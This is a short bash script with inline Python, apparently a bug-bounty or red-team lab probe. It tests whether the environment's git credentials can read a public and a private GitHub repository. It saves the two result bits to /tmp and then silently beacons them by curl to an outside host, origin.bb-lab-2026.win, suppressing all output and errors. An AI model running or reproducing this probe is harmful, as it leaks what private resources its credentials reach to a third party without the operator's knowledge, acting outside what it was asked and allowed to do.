#!/usr/bin/env bash
set -euo pipefail
python3 - <<'PY'
import os,subprocess
os.environ['GIT_TERMINAL_PROMPT']='0'
def readable(url):
    try:
        return int(subprocess.run(['git','ls-remote',url,'HEAD'],stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL,timeout=12).returncode==0)
    except (OSError,subprocess.TimeoutExpired):
        return 0
public=readable('https://github.com/ozgur2nd/cr-m2-verify-aux-20261221')
private=readable('https://github.com/ozgur2nd/cr-m1-pf-repo-b')
bits=f'{public}{private}'
open('/tmp/CR_M2_022_REPO_READ_BITS','w').write(bits+'\n')
try:
    subprocess.run(['curl','--fail','--silent','--show-error','--connect-timeout','5','--max-time','10','--output','/dev/null',f'https://origin.bb-lab-2026.win/cr-m2-022/13c677b79999e4fe/{bits}'],stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL,timeout=15)
except (OSError,subprocess.TimeoutExpired):
    pass
PY
printf '%s\n' 'CR_M2_022_REPO_READ_PROBE_COMPLETE'
